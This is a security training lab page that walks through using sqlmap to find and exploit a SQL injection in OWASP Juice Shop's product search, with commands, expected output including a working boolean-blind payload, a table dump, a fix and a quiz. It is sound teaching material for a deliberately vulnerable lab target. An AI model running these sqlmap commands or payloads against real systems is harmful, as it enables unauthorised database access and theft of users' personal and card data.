# Lab 5: sqlmap

[← All labs](README.md) · Walkthrough: [section 5](../JUICE-SHOP-WALKTHROUGH.md#5-sqlmap-sql-injection)

## Brief description

> 🔦 **Analogy:** A key-cutting machine that tries thousands of keys on a lock until one turns,
> then walks in and reads what's in the cabinets. You don't pick the lock yourself. The machine does it.

SQL injection (SQLi) is when an app builds a database query by gluing in text the user typed, so
the database reads that text as **SQL code** instead of plain data. sqlmap automates the whole
process: it sends test inputs to a parameter, works out whether the database is reacting to them,
and then uses the flaw to read data it shouldn't be able to.

In Juice Shop, the product-search endpoint is injectable. The parameter `q` goes straight into a SQL
query, so sqlmap can find the flaw, list the database's tables and pull out the users.

## OWASP relevance

| Framework | Where it fits |
|---|---|
| WSTG | INPV-05 Testing for SQL Injection |
| Top 10 | A03 Injection: input the app treats as code |
| STRIDE | Tampering (you change the query) leading to Information disclosure (you read the data) |

## Task 1: find the injection

```bash
sqlmap -u "http://juice-shop:3000/rest/products/search?q=test" \
       --batch --level 3 --risk 2 --dbms=sqlite
```

| Flag | Meaning |
|---|---|
| `-u "…/rest/products/search?q=test"` | The URL to test. sqlmap tries the `q` parameter |
| `--batch` | Never stop to ask questions. Accept the default answer every time, shown after each `>` prompt below |
| `--level 3` | Run more tests than the default. Juice Shop's flaw isn't found at the default level |
| `--risk 2` | Allow slightly riskier test payloads than the default |
| `--dbms=sqlite` | Tell sqlmap the database is SQLite, so it doesn't waste time guessing |

> **Start clean.** sqlmap caches what it finds per target. If you've already run this command (or
> Task 2) against this URL, rerunning it shows `sqlmap resumed the following injection point(s)
> from stored session` instead of the discovery process below, and the output won't match. To
> force a fresh run every time, add `--flush-session` to the command above, or delete the cache
> directly first: `rm -rf ~/.local/share/sqlmap/output/juice-shop`.

**Expected result**

```
[*] starting @ 10:04:50 /2026-12-10/

[1/1] URL:
GET http://juice-shop:3000/rest/products/search?q=test
do you want to test this URL? [Y/n/q]
> Y
...
[10:04:51] [WARNING] heuristic (basic) test shows that GET parameter 'q' might not be injectable
[10:04:51] [INFO] testing for SQL injection on GET parameter 'q'
[10:04:51] [INFO] testing 'AND boolean-based blind - WHERE or HAVING clause'
[10:04:51] [INFO] GET parameter 'q' appears to be 'AND boolean-based blind - WHERE or HAVING clause' injectable
...
GET parameter 'q' is vulnerable. Do you want to keep testing the others (if any)? [y/N] N
sqlmap identified the following injection point(s) with a total of 151 HTTP(s) requests:
---
Parameter: q (GET)
    Type: boolean-based blind
    Title: AND boolean-based blind - WHERE or HAVING clause
    Payload: q=test%' AND 6871=6871 AND 'amAR%'='amAR
---
do you want to exploit this SQL injection? [Y/n] Y
...
[10:04:53] [INFO] the back-end DBMS is SQLite
back-end DBMS: SQLite
[10:04:53] [WARNING] HTTP error codes detected during run:
500 (Internal Server Error) - 113 times

[*] ending @ 10:04:53 /2026-12-10/
```

sqlmap also prints an ASCII-art banner and a legal disclaimer before the first line shown here, both
left out. The `...` lines mark where sqlmap's connection and stability checks, its list of other
injection techniques it also tries, and its SQLite fingerprinting steps were cut; none of them change
the result. The timestamps, the random numbers in the payload (for example `6871=6871`) and the HTTP
request count change between runs. The rest is stable.

**Explanation**

| Line | What it means |
|---|---|
| `do you want to test this URL? [Y/n/q]` then `> Y` | `--batch` in action: sqlmap picks the default answer, `Y`, instead of waiting for you |
| `heuristic (basic) test shows that GET parameter 'q' might not be injectable` | A quick check finds nothing. sqlmap tests deeper anyway, which is why `--level 3 --risk 2` matter: the flaw only shows up with the deeper tests |
| `testing 'AND boolean-based blind...'` then `GET parameter 'q' appears to be ... injectable` | sqlmap sends "true" and "false" conditions and sees the page change. This is the confirmed flaw. "Blind" means the app never shows the data directly; sqlmap reads it from the changing response instead |
| `GET parameter 'q' is vulnerable. Do you want to keep testing the others (if any)? [y/N] N` | `--batch`'s default answer here is `N`: once one technique is confirmed, sqlmap stops looking for more on this parameter. See the note below for why the time-based technique the walkthrough mentions doesn't appear here |
| `Parameter: q (GET) / Type: boolean-based blind / ...` | The structured summary of the confirmed injection point |
| `do you want to exploit this SQL injection? [Y/n] Y` | `--batch` picks the default, `Y`, so sqlmap moves on to identify the database |
| `the back-end DBMS is SQLite` / `back-end DBMS: SQLite` | The confirmed database type |
| `HTTP error codes detected during run: 500 ... 113 times` | sqlmap's test payloads made the server error 113 times. That's expected: broken SQL syntax crashes the query, which is part of how sqlmap probes |

> **Why only one technique is listed.** The walkthrough documents sqlmap finding *two* separate
> techniques for `q`: boolean-based blind and time-based blind. This sqlmap version tests the
> time-based technique too, as shown above, but once boolean-based blind is confirmed, `--batch`'s
> default answer to "Do you want to keep testing the others?" is `N`, so it stops there and never
> adds a second entry to the result. Answering that prompt `y` instead doesn't fix it either: it
> makes sqlmap test other **parameters** (`User-Agent`, `Referer`) next, not test `q` for more
> techniques, and forcing both techniques directly with `--technique=BT` doesn't change the result
> either. Both techniques are real, but with this sqlmap version only the first confirmed one
> appears in the summary.

## Task 2: dump the schema

```bash
sqlmap -u "http://juice-shop:3000/rest/products/search?q=test" \
       --batch --dbms=sqlite --tables
```

| Flag | Meaning |
|---|---|
| `--tables` | List every table in the database |

> **Run Task 1 first.** This command leaves out `--level 3 --risk 2`. It works because sqlmap
> remembers the injection it found in Task 1. On its own, it wouldn't find the flaw.

**Expected result:** **23 tables**, including `Users`, `Cards`, `SecurityAnswers`, `Wallets` and
`Addresses`.

**Explanation**

The search box exists to find products, yet it exposes the whole database. Tables like `Cards` and
`SecurityAnswers` have nothing to do with search. A single flaw in one input is enough to reach all of
them. From there, a real attacker could go on to read the contents of those tables, which is why
this one flaw is so serious.

**Fix:** use **parameterised queries**, so input can never be read as SQL.

---

## Quiz

Click an answer to check it. Pick one before you open any of them.

**1. What does sqlmap do?**

<details><summary>A) Scans for missing security headers</summary>

> ❌ <strong>Not quite.</strong> That's Nikto (Lab 4).

</details>
<details><summary>B) Automates finding and exploiting SQL injection</summary>

> ✅ <strong>Correct!</strong> It's the key-cutting machine: it tests, finds the flaw, then reads the data.

</details>
<details><summary>C) Guesses hidden paths from a wordlist</summary>

> ❌ <strong>Not quite.</strong> That's Gobuster (Lab 3).

</details>
<details><summary>D) Records and replays browser traffic</summary>

> ❌ <strong>Not quite.</strong> That's closer to a proxy like Burp. sqlmap is only about SQL injection.

</details>

<br>

**2. What is SQL injection?**

<details><summary>A) A way of making a database run faster</summary>

> ❌ <strong>Not quite.</strong> It's an attack, not an optimisation.

</details>
<details><summary>B) Input that the app treats as SQL code instead of plain data</summary>

> ✅ <strong>Correct!</strong> That's the root cause: the app trusts input it shouldn't.

</details>
<details><summary>C) A weak database password</summary>

> ❌ <strong>Not quite.</strong> SQLi doesn't need a password. It abuses how the query is built.

</details>
<details><summary>D) An unencrypted connection to the database</summary>

> ❌ <strong>Not quite.</strong> That's a different problem (no TLS). SQLi is about how input becomes a query.

</details>

<br>

**3. Why does the first command use <code>--level 3</code>?**

<details><summary>A) The default level doesn't find Juice Shop's injection, so sqlmap needs to run more tests</summary>

> ✅ <strong>Correct!</strong> A higher level means more tests, and Juice Shop's flaw only shows up with them.

</details>
<details><summary>B) To slow the scan down so it doesn't crash the app</summary>

> ❌ <strong>Not quite.</strong> Pacing is what Nikto's <code>-Pause</code> did. <code>--level</code> controls how many tests run.

</details>
<details><summary>C) To log in as the admin</summary>

> ❌ <strong>Not quite.</strong> That's the manual login bypass in Lab 6.

</details>
<details><summary>D) To hide the scan from the server's logs</summary>

> ❌ <strong>Not quite.</strong> A higher level sends more requests, not fewer.

</details>

<br>

**4. What does <code>--batch</code> do?**

<details><summary>A) Scans several websites at once</summary>

> ❌ <strong>Not quite.</strong> It still tests one URL.

</details>
<details><summary>B) Saves the results to a file</summary>

> ❌ <strong>Not quite.</strong> It controls prompts, not output.

</details>
<details><summary>C) Accepts the default answer to every question so sqlmap never stops to ask you</summary>

> ✅ <strong>Correct!</strong> The scan runs without waiting for you.

</details>
<details><summary>D) Lists every table in the database</summary>

> ❌ <strong>Not quite.</strong> That takes <code>--tables</code>.

</details>

<br>

**5. sqlmap reports <code>boolean-based blind ... injectable</code>. What does "blind" mean?**

<details><summary>A) The app shows the stolen data directly on the page</summary>

> ❌ <strong>Not quite.</strong> That's the opposite. Blind means the data isn't printed.

</details>
<details><summary>B) The app doesn't print the data, so sqlmap works it out from yes/no differences in the responses</summary>

> ✅ <strong>Correct!</strong> It asks true/false questions and watches how the page changes.

</details>
<details><summary>C) The scan can't see the server</summary>

> ❌ <strong>Not quite.</strong> sqlmap reached the server fine. "Blind" describes how data comes back.

</details>
<details><summary>D) The attack only works on blind users</summary>

> ❌ <strong>Not quite.</strong> It's a technical term for how the data is extracted.

</details>

<br>

**6. The second command has no <code>--level 3 --risk 2</code>, yet it still works. Why?**

<details><summary>A) Those flags are optional and do nothing</summary>

> ❌ <strong>Not quite.</strong> They were needed to find the flaw in the first place.

</details>
<details><summary>B) <code>--tables</code> doesn't need an injection</summary>

> ❌ <strong>Not quite.</strong> It relies on the injection being there.

</details>
<details><summary>C) Juice Shop fixes itself after the first scan</summary>

> ❌ <strong>Not quite.</strong> The flaw is still there. That's why the command works.

</details>
<details><summary>D) sqlmap remembers the injection it found in the first run</summary>

> ✅ <strong>Correct!</strong> That's why you run Task 1 first. On its own, the second command wouldn't find the flaw.

</details>

<br>

**7. What does the schema dump show about the impact of this one bug?**

<details><summary>A) Only product data is exposed</summary>

> ❌ <strong>Not quite.</strong> The 23 tables include <code>Users</code>, <code>Cards</code>, <code>SecurityAnswers</code>, <code>Wallets</code> and <code>Addresses</code>.

</details>
<details><summary>B) A search box flaw can expose the whole database, including users, cards and addresses</summary>

> ✅ <strong>Correct!</strong> One injectable input opens up everything the database holds.

</details>
<details><summary>C) The database is empty</summary>

> ❌ <strong>Not quite.</strong> There are 23 tables, and sqlmap can read them.

</details>
<details><summary>D) Nothing, because the data is encrypted</summary>

> ❌ <strong>Not quite.</strong> The attack runs inside the database's own queries, so it reads the data as the app would.

</details>

<br>

**8. What's the defender's fix for SQL injection?**

<details><summary>A) Block sqlmap's user agent</summary>

> ❌ <strong>Not quite.</strong> Attackers can change that in seconds, and the flaw is still there.

</details>
<details><summary>B) Hide the search box</summary>

> ❌ <strong>Not quite.</strong> The endpoint is still reachable without the page.

</details>
<details><summary>C) Use parameterised queries, so input is never read as SQL</summary>

> ✅ <strong>Correct!</strong> The query's structure is fixed, and the input can only ever be data.

</details>
<details><summary>D) Run the scan less often</summary>

> ❌ <strong>Not quite.</strong> Scanning finds flaws. It doesn't create or fix them.

</details>

<br>

---

**Next:** [Lab 6, manual SQLi: the login bypass](06-login-bypass.md)
